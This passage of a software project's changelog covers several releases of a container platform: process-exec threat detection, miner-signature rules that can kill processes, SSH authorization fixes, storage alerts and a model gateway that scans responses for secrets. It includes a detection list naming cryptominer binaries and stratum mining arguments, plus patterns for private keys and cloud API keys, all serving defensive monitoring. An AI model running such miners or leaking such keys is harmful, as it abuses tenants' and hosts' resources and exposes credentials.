gains `Pid`. Operator doc: `docs/THREAT-DETECTION-SENTRY-GUIDE.md` → "Exec telemetry".
- **Threat detection flags known miners on exec, and can kill them** (#2638, part of #2711; design `docs/architecture/process-exec-guardrail.md` components 5 and 7). A new HIGH rule, `THREAT_RULE_ID_MINER_SIGNATURE` (7), matches every exec from the exec telemetry against a signature list: an embedded, versioned baseline of binary names (`xmrig`, `minerd`, `cpuminer*`, `nanominer`, `t-rex`, `lolminer`, `nbminer`, `gminer`; basename or comm, glob, case-insensitive) and argv markers (`--donate-level`, `stratum+tcp://`, `stratum+ssl://`, `--coin `, `-o <host>:<port>` for each default stratum port), plus operator entries. The baseline carries no SHA-256 entries (decided on #2711 Q2); the `sha256` kind is for operator-added hashes, computed off the exec path only when such entries exist and nothing cheaper matched (64 MiB cap, 200 ms budget). Subject is `<kind>:<pattern>`, evidence the exec with `matched`. New RPCs `ListMinerSignatures`, `AddMinerSignature`, `RemoveMinerSignature` (`/v1/security/miner-signatures`; remove takes `kind` and `pattern` as query parameters) and `containarium security miner-signatures list|add|remove`; mutations need `security:write` and admin. `ProcessPolicy` gains `optional bool kill_process = 4`, default false at every level and merged field by field: with it set, a signature match also SIGKILLs the process from the host after pinning it (pidfd) and re-checking `/proc/<pid>/cgroup` against the container's cgroup, never the container's init; the policy action (alert, throttle, freeze) still applies. Every attempt is audited (`security.action` `kill` with the pid, or `kill-skipped` with the reason), the finding's response sets `process_killed`, and an action row opened by the same finding records `killed_pid`. `process-policy set --kill-process=true|false`; `security findings` now prints exec evidence and the response. The kill and the throttle/freeze run on the responder's own bounded worker (256 jobs), never on the exec ring consumer; a full queue drops the response, logged and audited as `response-dropped`; before acting the worker re-reads the finding and skips (audited `response-skipped`) one resolved or released after it was queued, so a queued response never undoes an operator release. The no-pidfd fallback refuses rather than kill unpinned. A glob argv token without `=` never matches a `key=value` argument, so ssh's `-o ProxyJump=bastion:4444` is not a stratum hit; glob option tokens such as `-o` match case-sensitively (`-O` is another flag); the baseline also has `--coin=*` and, per stratum port, `-o<host>:<port>`, `--url <host>:<port>` and `--url=<host>:<port>`. Off on a degraded backend like the other responses. A renamed miner with a clean command line is caught only by the mining-behavior rule. MCP tools for the signature list are not part of this change.
- **MCP tools for the miner-signature list and the `kill_process` policy field: `list_miner_signatures`, `add_miner_signature`, `remove_miner_signature`; `security_process_policy_set` takes an optional `kill_process`** (#2763, part of #2711). Thin wrappers over the same `/v1/security/miner-signatures` and `process-policy` routes the `containarium security miner-signatures` and `process-policy set --kill-process` CLI verbs call, using the generated protobuf types; `kind` is the `MinerSignatureKind` enum (`name`, `argv`, `sha256`) validated before any request is sent, and `kill_process` is sent only when given so omitting it inherits. List needs `security:read`; add, remove and set need `security:write` (the daemon still requires admin).
- **Per-pool storage capacity signal: daemon log, gauges and built-in alerts** (#2823, part A). A ZFS pool backing Incus filled up and stopped every container on the host from writing, core Postgres included, and nothing alerted: the host disk series sums every pool and its reads sit behind the cached `/1.0/resources` call (#2325). Every daemon now reads each pool's used and total bytes every 60 s through `GET /1.0/storage-pools/<name>/resources` on a client with a 10 s timeout, and never through `/1.0/resources`. It logs a `WARN` (≥ 85 %) or `CRIT` (≥ 95 %) line at startup when a pool is already past a threshold, and again on every level change. A read that hangs or fails is logged once and the last snapshot is kept, so it never blocks. Where a metrics pipeline runs, the new gauges `storage_pool_used_bytes` and `storage_pool_total_bytes{pool, backend_id}` feed a `storage_pool_alerts` group: `StoragePoolFillWarning` (≥ 85 % for 10 m) and `StoragePoolNearlyFull` (critical, ≥ 95 % for 2 m). The thresholds are fixed; override them with custom alert rules. Read from the Incus ZFS driver and not verified on a live pool: Incus' ZFS numbers exclude slop space, so 95 % here is about 92 % of zpool capacity. Peer backends' pools in `SystemInfo`, the CLI and MCP follow in part B; ZFS fragmentation is #2853.
- **Sentinel SSH enforce mode routes every offer itself, so a denied key can no longer log in behind an earlier credential** (#2741, #2629, #2815). sshpiperd v1.6.1 moves its plugin chain only forward within a connection, so after the enforcing plugin deferred a certificate or an allowed key, yaml's static `authorized_keys` judged every later offer, including a key the daemon denies. With `--ssh-authz-enforce` the plugin now routes every offer it does not refuse through the yaml plugin's own checker over `--sshpiper-config` and returns the upstream itself, so the chain never advances past it. It fails closed on an unknown login (`DENY UPSTREAM_UNAVAILABLE`, no grace, logged as `routing not ready, keystore not yet synced` or `no synced backend lists the login`), accepts `publickey` only, and, because sshpiperd copies no plugin metadata onto a routed connection, writes the session `open` and `close` records itself (including the `proxy_shutdown` close), with `enforced=true`, the routed target and the decision. The per-connection decision stash is bounded (10,000 connections, 10 minutes); an evicted decision still yields a record, without credential or decision. `ssh-session-plugin` skips connections whose credential it never saw, so each session is recorded once. Audit-only mode still defers and the static file decides there. Real-sshpiperd tests cover an untrusted certificate then a denied key, an allowed key then a denied key, and a password attempt first. Off by default; see Upgrading and `docs/SENTINEL-SSH-AUTHZ.md`.
- **`containarium` records the stack a box was created with** (#2163, #2849). The requested stack is stamped as `user.containarium.stack` at create and returned in `ContainerInfo` and `BoxStatus` (it was always empty). Kubernetes boxes and boxes created before this release report an empty stack. `PodmanEnabled` stays `true` for every box, now documented: Podman is installed in every box image.
- **SSH device key rotation: `containarium ssh rotate [--name] [--server]`** (#2536, #2523). Generates a fresh Ed25519 key beside the old one, asks the server for a challenge, signs it with an SSHSIG proof of possession, registers the key under the device name, confirms the returned fingerprint, and only then points the managed SSH config at the new key; the old key stays through the server's overlap window. `containarium login` now also removes locally the CLI-owned keys the server has retired (never a key another configured server still lists as active, never personal keys) and prints a notice when a key expires within 7 days. Needs a server that serves the challenge endpoint (see Upgrading).
- **`containarium crew plan validate <file>` and `CrewService.ValidateTaskGraph`** (#2803, #2826; slice 1 of #2369). A TaskGraph (proto `TaskNode`, `TaskEdge`, `TaskGraphLimits`, `TaskGraph`) is a goal split into subtasks assigned to a crew or a skill and wired by depends-on edges. `pkg/core/taskgraph` rejects a cycle, an unknown crew or skill, and a graph over its node or depth limit (platform caps 32 nodes and depth 8; a graph may tighten them, never raise them) and returns a deterministic dependency order. The CLI reads YAML or JSON and validates against the embedded catalogs, or against the daemon's through `POST /v1/task-graphs:validate` with `--server`.
- **`containarium guardrail status [--json]` and `GET /v1/guardrail/status` report which response policy is in effect** (#2737, #2852; slice B of #2575). The answer is `BASELINE` (no policy was ever set; built-in log-only rules), `ADMIN` (the stored policy has an inbound BLOCK rule; it decides and the baseline is off) or `NONE` (a policy exists without an inbound BLOCK rule, so responses are not scanned), with the policy revision, the blocked inbound kinds and the baseline rule ids. Any authenticated caller may read it; a policy-store read error is an error, never `NONE` or `BASELINE`.
- **OpenSSF Scorecard is measured in CI, with a pinned baseline** (#2791, #2827). A new `scorecard.yml` workflow runs the pinned Scorecard action; `docs/security/SCORECARD.md` records the baseline and how to read it.

### Changed

- **The model gateway scans responses against a baseline rule table when no admin guardrail policy exists** (#2736, #2744; slice A of #2575). Before, with no policy set, responses were not scanned. Now PEM private-key headers, AWS access key ids, Google API keys and Azure storage account keys are detected log-only: the body is teed to the client as it arrives and the copy is scanned after the proxy has written it, so streamed responses are not held. Each detection is logged, counted on `/__gateway/status` and written to the audit log as `model_gateway.inbound_detection` with rule id, kind and action, never the matched text. Content-encoded responses pass through unscanned and are counted as `baseline_unscanned`. The admin-policy hold-and-block path is unchanged, and an admin policy with an inbound BLOCK rule switches the baseline off.
- **The 80/443 Caddy DNAT now hairpins in the kernel** (#2732, #2263 slice A, #2743, #2757). The PREROUTING rule matches `-m addrtype --dst-type LOCAL` instead of excluding the bridge subnet by source, so a box that opens the host's own address reaches the proxy, and traffic merely forwarded through the host is no longer captured. On upgrade the new rule is added before the old `! -s <bridge-subnet>` rule is removed, so inbound 80/443 always has a DNAT; the old rule is matched as a network, so hosts whose bridge is reported in gateway form (`a.b.c.1/24`) are cleaned up too, and an unparsable subnet deletes nothing and logs a warning.
- **The sentinel `ssh-authz-plugin` caps a cached `ALLOW` at `--ssh-authz-grace`, and offers `publickey` only** (#2740, #2742, #2815). A control plane's `cache_ttl` can no longer extend the outage-admit window past the grace (default 5m). Password, keyboard-interactive and `none` attempts are refused by the plugin in both modes. See Upgrading.

### Fixed

- **The finding webhook now delivers every box of a shared miner-signature finding, and the finding never reads `RELEASED` while a box is still throttled** (#2820, #2779). Two boxes of one tenant running the same miner share one finding. The webhook described only the first box: box B's throttle was suppressed (the response state was already `APPLIED`), B's release likewise, and the resolve fell inside the 30 s release+resolve coalescing window opened by A's release, so a consumer was told the incident was `RELEASED` while B was still throttled and never learned it resolved; `findings list` showed the same `THROTTLE RELEASED`. Now each box's apply, release, TTL expiry and failure is its own post naming the box, in the new `FindingResponse.container` (field 12) and in the post's top-level `container`; the delivery gate tracks the response state per (finding, box), while severity, the re-notify interval and the kill outcome stay per finding, so a miner respawning on several boxes is still about one post a minute. While any box holds an applied action the finding's stored and displayed response is that box's `APPLIED` record (`findings list` prints `response THROTTLE APPLIED on box-b`), not another box's release, expiry or failure. Releasing the last box records the release and resolves the finding in one write, delivered as one post with finding `state: 2` (resolved) carrying the `RELEASED` record; for a single box that is still one post on release, which now also says resolved. The time-window release+resolve coalescing is gone: every resolve is delivered. `ReleaseProcessActionResponse` gains `released = 3`, the released box's own record, which the CLI's `Released THROTTLE on <box>` line and the MCP tool use. A finding already held open by another box's applied action (not only a queued response) stays open on release; that part (#2779) already held since #2772 and now has a regression test. The response JSONB gains a `container` key; no migration (rows written before read with no box).
- **The EKS/GKE and kind walkthroughs' `helm install` no longer fails on the hand-made gateway namespace** (#2776). The walkthroughs create `agent-gateway` by hand so the sshpiper Secrets exist before install, but the chart also renders it, and Helm 3 refuses to adopt a namespace without its ownership metadata (`invalid ownership metadata`). New `gateway.createNamespace` (default `true`, so the chart renders exactly what earlier releases did and upgrades are unchanged); the walkthroughs now pass `--set gateway.createNamespace=false`. Do not flip an existing release from `true` to `false`: Helm would delete the namespace and its Secrets on upgrade. Render tests pin the default, the walkthrough flags, and parity of the default Namespace with the previous chart.
- **The store-integration lane no longer fails on the intentional opt-in test `TestCredentialDockerEndToEnd`** (#2847). The no-silent-skip guard counted its deliberate skip (it needs `CONTAINARIUM_CREDENTIAL_DOCKER_E2E=1` and a Docker fixture) as a quiet database. The guard now exempts an explicit allowlist of opt-in tests by exact name; every other `--- SKIP`, including subtests, still fails the job.
- **A miner process killed by `kill_process` is now delivered by the finding webhook** (#2775). With the `ALERT` policy the kill leaves `response.state` at `NONE`, so the re-notify gate (#2718) saw no transition and the webhook never said a tenant's process was killed. The gate now also keys on the kill outcome: the first kill is a second delivery whose `response` carries `process_killed`, the host `killed_pid` and a `kills` count; later kills of a respawning miner are delivered at most once a minute with the latest pid; a skipped kill carries `kill_skip_reason` (enum `KillSkipReason`: PID_REUSED, PROCESS_GONE, CONTAINER_INIT, POLICY_UNREADABLE, OTHER; detail stays in the audit log). Under `THROTTLE`/`FREEZE` the `APPLIED` post carries the kill; a release, TTL expiry or orphan sweep on a box that killed names the finding's latest killed pid and count (a box that killed nothing writes no kill of its own and the stores keep the finding's kill whole, #2772), and a recorded skip reason is carried either way, so a refused kill keeps its reason on the `RELEASED` post. The first kill and the first skip of a finding are each immediate once; after that a changed outcome waits for the minute, so a miner that alternately dies and escapes the signal is one post a minute, not two. A re-fire that adds nothing (the same skip again, or `kill_process` turned off) neither rewrites the response nor reaches the webhook. `containarium security findings` prints the kill facts (`process killed (pid 25872, kills 3)`, `kill skipped: CONTAINER_INIT`) and `--json` carries `killedPid`, `kills` and `killSkipReason`. New `FindingResponse` fields `killed_pid = 9`, `kill_skip_reason = 10`, `kills = 11`.
- **Exec telemetry no longer wakes the daemon once per exec** (#2774). On an 8-vCPU KVM guest at ~800 execs/s from a box, the kernel program plus the daemon's ring consumer cost ~7 % of host CPU against the < 1 % bar: every record was submitted with a wakeup (irq_work and, on a VM, an IPI), and the consumer woke in epoll for each one. `execwatch.bpf.c` now submits with `BPF_RB_NO_WAKEUP`, and `netbpf.ConsumeExecEvents` drains the ring on a Go ticker every `ExecDrainInterval` (50 ms) in one batch, reading with a deadline of now so it never sleeps in epoll, skipping the read when the ring is empty, reusing one record buffer, and re-draining at once after a drain of 256 or more records. A timer, not a blocking `epoll_wait` with a timeout: returning from a long blocking syscall wakes Go's sysmon into ~60 context switches per drain. The reader is closed only after the loop returns, because its `AvailableBytes` takes no lock. The added detection latency is at most 50 ms, inside the miner-signature rule's < 10 s budget. The exec ring grows from 1 MiB to 4 MiB (~5,090 records), so a host-wide burst has to exceed ~100,000 execs/s within one 50 ms interval before events are dropped; dropped events are counted in `exec-events-lost`, which operators should alert on (`docs/THREAT-DETECTION-SENTRY-GUIDE.md`). The record layout, cgroup filtering and the 5.8 kernel floor are unchanged. Pair the object with the daemon: an `execwatch.bpf.o` built before this change still loads and works on this daemon (the timer drain delivers its events; it just keeps the kernel-side wakeup cost), but an object built from this change on needs this daemon or newer — an older daemon blocks in an `epoll_wait` the kernel never wakes, so the ring fills and `exec-events-lost` climbs while `exec-telemetry` still reports `ok`. The `ebpf-load` lane's `TestExecWatch_OverheadMeasurement` now runs the exec load from a separate, steadily paced process, measures the program by `BPF_STATS_RUN_TIME` and the consumer by its process CPU, compares against the old per-record wakeup (an object loaded with `exec_wakeup_per_record` set, read by the old blocking loop), and fails above 1 % of host CPU. On the 4-CPU runner it measures ~0.1 % of host CPU at 1,000 execs/s, against ~0.7 % for the old shape. The old lane under-reported because its load generator shared the consumer's process.
- **`containarium security exec-events` (and every other server-streaming REST call) no longer stops after the first event on a backend with an audit store** (#2773). The audit and metrics HTTP middleware response-writer wrappers had no `Unwrap()`, so grpc-gateway's per-chunk flush failed with `http.ErrNotSupported` and the stream ended with `unexpected type of web server`. The two byte-identical wrappers are now one shared `httpx.StatusWriter` with `Unwrap()`; the model gateway's status writer drops its own no-op `Flush()` (which shadowed `Unwrap` for `http.ResponseController`) and the events SSE handler flushes through `http.ResponseController` instead of a `w.(http.Flusher)` assertion, so it streams under the audited chain too (the 500 "SSE not supported" is kept only for `http.ErrNotSupported`). The REST chain (cors → auth → audit → `GuardSSHAuthzPath` → mux) is built by one `wrapHTTPHandler` that both the daemon and the streaming test call, so the test proves the production chain. `metrics.HTTPMetricsMiddleware` is not part of that chain (it is not wired in the daemon).
- **A queued miner response is no longer cancelled by a release on another box** (#2766, follow-up to #2638). Miner-signature findings are keyed per tenant and pattern, so two boxes of one tenant running the same miner share one finding; the queued-response guard read the release from that shared finding, so releasing box A (or A's TTL expiring) silently skipped box B's queued throttle, freeze or kill. The worker now checks the release on the job's own box and for the job's own finding (that box's latest `security_actions` row for the finding; a release of another finding's action on the same box does not count); a release on that box, or a resolve of the finding, still skips the job and is audited `response-skipped`. A store read that fails no longer skips the job (the worker reads again under its lock and otherwise acts on the queued copy); only a definite release or resolve does. A queued job's time is truncated to the microsecond, the precision of the stored `released_at`, so a release in the same microsecond still skips it. An operator release leaves a shared finding open while another box still holds it — an action still open on that box, or a response queued for it — (`release` audit `finding_kept_open=true`; `ReleaseProcessActionResponse.finding_kept_open`, and the CLI and MCP tool say `Finding #N kept open: another box still has a response`), and it is resolved when the last box is released. If that last queued response ends without an action (an ALERT policy, a degraded backend, a policy read error, a failed apply, or a skip) the worker resolves the finding itself (audited `resolve`) rather than leave it open with nothing to release. The response always targets the box whose exec matched. `process_killed` is now sticky in the finding store (both Postgres and in-memory): once a kill is on record for a finding no later response clears it, including a release, TTL expiry or orphan sweep on a box that killed nothing, whose own record carries only that box's `killed_pid`; it is also recorded when the policy read fails after the kill. The sentry guide lists two remaining baseline false positives (`curl -ofile:3333`, a scheme-less `--url=localhost:4444`).
- **The finding webhook now reports what the process responder did** (#2718, part of #2711). The webhook was queued when a finding was recorded, before the responder acted, and recording the response never notified, so the only delivery for a mining finding said `response: NONE` and an operator learned of the throttle, its release, expiry or failure only by polling. A response transition (`APPLIED`, `FAILED`, `RELEASED`, `EXPIRED`) is now delivered at once, inside the re-notify interval, the way a severity escalation is; a repeat with an unchanged response is still suppressed. An operator release, which also resolves the finding, is one delivery (the release), not two; a TTL expiry or orphan-sweep release leaves the finding open, so its later resolve is still delivered.
- **`containarium security sentry status` no longer reports OK while the process responder is ALERT-only** (#2719). When findings were persisted but the `security_actions` store failed to initialise, or the responder could not be constructed, THROTTLE/FREEZE policies were silently inert. The status is now `DEGRADED (<cause>): responses disabled` (e.g. `DEGRADED (security_actions store unavailable): responses disabled`), and the sentry-health loop raises a MEDIUM sentry-unavailable finding for it, as it does for a missing CPU sampler.
- **`agent-runtime-bundle.tar.gz` and the Helm chart `.tgz` are now listed in the release's `SHA256SUMS.txt`** (#2702). Both were on the Release page with no checksum in that file, as was `sdlc-skills.tar.gz`; the first two steps in `build-and-release` now append the bundles, and the chart job downloads, appends and re-uploads the file (before `sign-release` signs it). `release.yml` fails before publishing if a listed file does not match. Not listed by design: the air-gapped install bundle (covered by its `.sha256` sidecar), the `.sha256` sidecars, `SHA256SUMS.txt` itself and the `.sigstore.json` signatures. `docs/RELEASE-PROCESS.md` has the verification command.
- **Backup dumps are streamed with bounded staging instead of being buffered whole** (#2303, #2838). Create streams the container dump through optional age encryption into a private staging file while hashing the stored bytes; Restore and Verify hash the whole stored archive first and decrypt straight into the target container's temporary file, and the complete age stream must authenticate through EOF before any `pg_restore` runs. Encrypted plaintext is never staged on the daemon host, and failed or partial target files are removed. Plaintext and stored ciphertext are each limited to 16 GiB by default (`WithMaxDumpBytes` sets another bound); an oversized source, downloaded object or archive fails with `backup dump exceeds size limit` and no partial backup is indexed. GCS downloads stream through the same bound even when recorded metadata understates the size, with unique temporary files removed on failure or close. The Incus client streams file uploads without buffering; a forward-only stream cannot replay after an HTTP redirect and fails explicitly. See `docs/DB-BACKUP-OPERATIONS.md`.
- **SSH audit records are no longer lost at sentinel shutdown** (#2830; follows #2419). The ssh-ban plugin stops accepting callbacks and control RPCs, waits for in-flight ones, then sweeps and reports open failure windows and drains the queue before closing the sink. The whole shutdown is bounded at 5 seconds; on deadline it is logged ("queued or final audit records may be lost") and the sink stays open until the recorder returns instead of being closed under it.
- **False credential-expiry alerts for refreshable sign-ins are gone** (#2790, #2833). For Claude, the daemon now alerts only when the access token has been expired for more than 24 hours or a run failed with a typed authentication error; one recently expired, refreshable token no longer alerts, even across sweeps. The agent runtime records OAuth-sourced failures as metadata-only episodes (`~/.local/state/containarium/claude-auth-state.json`, 0600, no credential values); the daemon consumes them through `agent-runtime-credential-state snapshot/ack` and persists them in `code_credential_watch_episodes`, so episodes survive restarts and a failure, recovery, failure sequence between sweeps still alerts twice. `containarium agent credential-status` still reports raw expiry. The in-box helper ships in the agent-runtime bundle; see Upgrading.
- **A console-attach WebSocket upgrade follows the terminal route's `Origin` rule** (#2721, #2739). Both routes share one upgrader (origin policy, refusal body, `Sec-Websocket-Version: 13`), so console attach no longer carries its own separate origin check.
- **A race in the in-memory threat-finding store is fixed** (#2748, #2758). `MemFindingStore.Upsert` read the stored finding after releasing its lock and returned the shared pointer; it now hands out a copy taken under the lock.

### Documentation

- **Contributor rules for dependency, build and CI changes** (#2796, part of #2649). `CONTRIBUTING.md` gains a "Dependencies, build and CI changes" section (the paths we review closely, how to propose a new dependency, the checks CI runs today, and the supply-chain gates that are still planned), `SECURITY.md`'s scanning section now lists the licence gate, release SBOMs and cosign signing beside gosec, govulncheck and Trivy, and a new pull request template carries a checklist for the repo's conventions.
- **`docs/security/PROCESS-GUARDRAIL.md`: operator guide to the process guardrail** (#2639, part of #2711; reconciled with the second verification pass). One page on how to turn the guardrail on safely: the three rules (`mining-behavior`, `miner-signature`, `sentry-unavailable`), the policy ladder `ALERT`, `THROTTLE`, `FREEZE` and the optional `kill_process`, release and TTL semantics, exec telemetry (kernel floor, status lines, the measured overhead), the rollout order (sentry armed, about four weeks of `alert`, `throttle`, `freeze`), webhook response delivery, the evasion limits, and what a tenant with root can and cannot do. Command samples (`sentry status`, `process-policy get`, `exec-events`, `miner-signatures list`, `findings list`, release messages, webhook posts) follow the verification pass's real outputs; the measured overhead is 0.063 % of host CPU above idle at 1,000 execs/s. The known webhook limitation for a finding shared by several boxes is noted with #2820.
- **`docs/EKS-GKE-DEPLOY.md` walkthrough fixes** (#2771, #2776). The gateway upstream key is created before the Helm install examples, the install commands pass `gateway.upstreamKeySecret` and `gateway.upstreamPublicKey`, the flow is clarified, and the `gateway.namespace` fail message now tells you to disable gateway routing with `--set gateway.enabled=false --set gateway.namespace=""`.
- **`TRADEMARKS.md` and the SSH live-authorization design** (#2752, #2756, #2514). A trademark policy with no response-time promise, and a design note for live SSH authorization, device approval and key rotation (`docs/SSH-LIVE-AUTHORIZATION-DESIGN.md`).
- **Sentry guide covers the process responder, the standalone CPU sampler and the new finding types** (#2717, #2723).

## [0.109.0] - 2026-10-19

### Added

- **`containarium create --no-auto-sleep`, the `disable_auto_sleep` create field and the MCP `create_container` input `disable_auto_sleep`** (#2759, criterion 2). The opt-out for a hosted platform that defaults some orgs to a 30-minute idle-stop; a standalone daemon never enables auto-sleep unless `idle_stop_minutes > 0`, so it ignores the field. Combining it with `--idle-stop` is rejected (`InvalidArgument`). New proto field `CreateContainerRequest.disable_auto_sleep = 28`; the client `CreateContainer` helpers gain a `disableAutoSleep` argument.
- **CI blocks dependencies with a non-allowed licence** (#2561). New `licenses` workflow runs `scripts/ci/check-licenses.sh` (go-licenses over the full transitive graph of the daemon, platform MCP, agent-box, model gateway and the client CLI) when `go.mod`/`go.sum` change and weekly. Allowed: Apache-2.0, MIT, BSD-2/3-Clause, ISC, Unlicense, MPL-2.0; GPL, AGPL, LGPL, SSPL, BUSL and unrecognised licences fail. Today's graph passes; the only exception beyond this repo is `rootless-containers/proto/go-proto` (no licence file in the module, Apache-2.0 upstream). Policy and exceptions: `docs/security/DEPENDENCY-LICENSES.md`.
- **Each release attaches an SBOM for every Linux binary** (#2561). `release.yml` runs syft (pinned) over `containariumd`, `containarium`, `mcp-server` and `agent-box` for linux/amd64 and attaches `<binary>-linux-amd64.spdx.json` (SPDX 2.3, read from the shipped file's embedded module list) to the GitHub Release; each is listed in `SHA256SUMS.txt`, and the build fails if a document has no packages. The release notes gain an "SBOMs" section. Container images already carried their own SBOM and provenance. Not covered: the `agent-runtime` Node bundle, and the darwin/windows builds (same modules as the Linux builds). `scripts/release/generate-sboms.sh <dir>` reproduces it locally.
- **Failed SSH authentications and bans reach the tamper-evident audit store** (#2419, ISO 27001 A.8.15). The sentinel's `ssh-ban-plugin` takes `--records-file` and writes what it already counts per source IP into the SSH session records file, so the existing shipper delivers it: `ssh_auth_failed` (one row per source IP when its ban window ends below the ban budget, with the failure count), `ssh_banned` (one row per ban, with the failure count and when it lapses) and, when the volume cap is hit, one overflow `ssh_auth_failed` row per minute carrying `suppressed_count`. They have no login, target or credential, and go to the sentinel's `--ssh-session-default-backend` (without one they are skipped like any unroutable record). Volume is bounded: one row per source per window, at most `--audit-max-records-per-minute` (default 600) summaries a minute, bans never capped, and the authentication path only enqueues. New wire phases `SSH_SESSION_PHASE_AUTH_FAILED` and `SSH_SESSION_PHASE_BANNED` with fields `failure_count`, `banned_until`, `ban_listener`, `suppressed_count`. Off by default (Terraform `ssh_ban_audit_records`). Upgrade backends first: an older backend rejects the new phases and the shipper stops shipping to it until upgraded. The journal line fail2ban reads is unchanged. See `docs/SENTINEL-SSH-SESSION-AUDIT.md`.
- **A release now proves the tunnel client and sentinel work together before it is published** (#2469). `scripts/ci/tunnel-smoke.sh` runs the built `containariumd` as a sentinel and as a tunnel client (pin read with `sentinel tunnel-identity`, registration asserted over TLS, a request round-tripped through the tunnel), and a second step repeats it with the previous release's `containariumd` as the client. Both run in `release.yml` before the GitHub Release is created. Checked by hand: it passes on v0.101.2 and the current build and fails on v0.101.1, the release that shipped a client requiring a pin its sentinel could not supply. `docs/RELEASE-PROCESS.md` gains an upgrade-notes and paired-change checklist for the release PR.

### Changed

- **The terminal WebSocket's no-`Origin` exemption follows a validated bearer, not a present one** (#2696, follows #2698). Since #2698 the terminal route accepts an upgrade with no `Origin` from a non-browser client that sends a bearer in `Sec-WebSocket-Protocol` or `Authorization`. The upgrader now grants that only when the route wrapper has run `ValidateToken` on that bearer and recorded it on the request context, so a request that reaches the upgrader with an unvalidated bearer is refused with `origin required`. Allowed-origin handling, the 403 bodies, token validation and the tenant check are unchanged.
- **`InstallClamav` is owner-only, like the scan trigger** (#2692, follows #2655). Installing ClamAV runs commands inside the customer's box, so only the box's owner may ask: an administrator no longer bypasses the check, and a system container is refused. A service credential carrying the literal `security:trigger-for-owner` scope (the managed control plane acting for an owner it already authorized) still passes, as for `TriggerClamavScan`. A box on a peer backend is checked again by the daemon that owns it.
- **Security claims in the README and docs now match the evidence** (#2558). The README headline no longer says "no cross-tenant leakage" (tenant-to-tenant isolation is opt-in, per `docs/security/multi-tenant-isolation.md`), and the audit-log claim says what the hash chain does and does not defend against. New `docs/security/CLAIMS.md` lists each README security claim with its status (backed, opt-in, scoped, not verified) and evidence. The model-gateway, tracker-broker and inbound-guardrail design notes no longer say "not yet built"/"proposed" for work that has shipped. A lab node name and real IPs were scrubbed from `docs/EGRESS-VIA-CLIENT-DESIGN.md`.

### Fixed

- **The Helm chart pins the sshpiper gateway image to the chart's appVersion, and the required gateway value is documented** (#2703, #2725).
- **Each release publishes a `.sha256` for the Helm chart** (#2697, #2699). The `helm-chart` job attaches the chart after `SHA256SUMS.txt` is already written, so the chart had no checksum anywhere; it now uploads `containarium-k8s-<version>.tgz.sha256` beside the chart, matching the SDLC skills and air-gapped bundles. `docs/RELEASE-PROCESS.md` now describes the real asset set and the chart checks in verification.

## [0.108.0] - 2026-10-19

### Added

- **The Kubernetes Helm chart is versioned and published with each release** (#2574). The release workflow stamps `containarium-k8s` with the release version (chart `version` = the tag without `v`, `appVersion` = the exact `vX.Y.Z` image tag), renders it to check the daemon image is that release's, pushes it to `oci://ghcr.io/footprintai/charts/containarium-k8s`, attaches the `.tgz` to the GitHub Release, and prints the chart version and an install command in the release notes. The in-repo `Chart.yaml` now carries development placeholders (`0.0.0-dev`, `latest`) instead of `0.1.0`; the `helm-lint` job proves a stamped chart renders its own release image. `docs/EKS-GKE-DEPLOY.md` documents installing a released chart and what CI actually exercises. Not done: signing the chart (waits on the release-signing work, #2561) and an install/upgrade test of the published chart against a cluster.

- **`process-policy set` changes only the fields it carries** (#2675). A request used to replace the stored policy wholesale, so tuning the mining thresholds wiped the configured action, allowance and TTL (the result depended on the order of two `set` calls) and a lone `--action` dropped the allowance and TTL. An unset action, `throttle_allowance` or `ttl` now keeps its stored value, at the backend default and on a container override; a thresholds-only set on a fresh backend stores no policy.
- **The mining-behavior window has a floor: 3 minutes** (#2674). At the 30 s CPU sample cadence a window under about 150 s can never meet the rule's coverage requirement, so it was accepted and then never fired (verified on a live guest: samples=4 coverage=1m30s against 96 s needed for a 2 m window). `process-policy set --rule mining-behavior --window` now rejects windows below `MinMiningWindow`, and a test drives every accepted window on the real cadence.
- **THROTTLE is now a hard CPU cap** (#2676). The process responder wrote the policy's `10%` straight to Incus as `limits.cpu.allowance`, which Incus reads as a soft share: on a verified host the kernel `cpu.max` went from a 2-core quota to `max` and the "throttled" box still ran at 2.0 cores. `throttle_allowance` now means N percent of one core and is applied as the hard quota `Nms/100ms` (an explicit `Xms/Yms` is kept), never looser than the box's existing hard cap. Release still restores the recorded limits verbatim. The real-Incus e2e now reads the kernel's `cpu.max`.
- **The sentry-unavailable finding now also fires when the CPU sampler cannot run** (#2660). An armed backend whose `cpu_sampler` status begins `unavailable` (for example no metrics collector and no usable Incus client, #2645) is blind to CPU, so the `mining-behavior` rule cannot fire; it now raises the same MEDIUM `SENTRY_UNAVAILABLE` finding with the stable subject `cpu-sampler unavailable` (the sampler's detail is in the evidence note), combined with any other sentry fault in one finding, and resolved when the sampler reports `metrics-collector` or `standalone (30s)`.
- **`containarium security clamav install <box>` installs ClamAV and its signatures inside a box** (#2659, part of #2631). Needed for the tenant-run malware scan, which reports `not_installed` otherwise. Started by the box owner; the install runs in the box and the result is a typed `ClamavInstallOutcome` (installed, already present, unsupported OS family, unsupported size under 4 GB RAM, failed) with a fixed message, no package output kept. Idempotent. Also the `install_clamav` MCP tool and `POST /v1/security/clamav-install`. Debian/Ubuntu boxes only; boxes on a peer backend are not forwarded yet.
- **Malware scans run inside the tenant's own box** (#2658, part of #2631). A requested ClamAV scan now executes in the box as the unprivileged `nobody` user holding only `CAP_DAC_READ_SEARCH` (read bypass, no write), bounded by a 30-minute `timeout`, instead of mounting the tenant's rootfs into a platform container. Only a clean `clamscan` exit with no findings is `clean`; error, timeout, out-of-memory kill, a stopped box and an unreadable result are `incomplete` with a reason, a box under 4 GB RAM is `unsupported_size`, and a box without ClamAV or signatures is `not_installed`. The stored report keeps signature names with counts, never file paths. `ClamavReport` gains `status_enum` (new `ClamavScanStatus`) and `reason`; the string `status` is unchanged. A second request while a scan is pending or running returns `AlreadyExists`. The verdict is self-reported by the box.
- **MCP tools for the process policy: `security_process_policy_get`, `security_process_policy_set`, `security_process_policy_release`** (#2666, part of #2641). Thin wrappers over the same `/v1/security/process-policy` routes `containarium security process-policy get|set|release` calls, using the generated protobuf types; the action is the proto enum (`ALERT`, `THROTTLE`, `FREEZE`) validated before any request is sent. `get` needs `security:read`; `set` and `release` need `security:write` (the daemon still requires admin). The mining-behavior thresholds stay CLI-only.
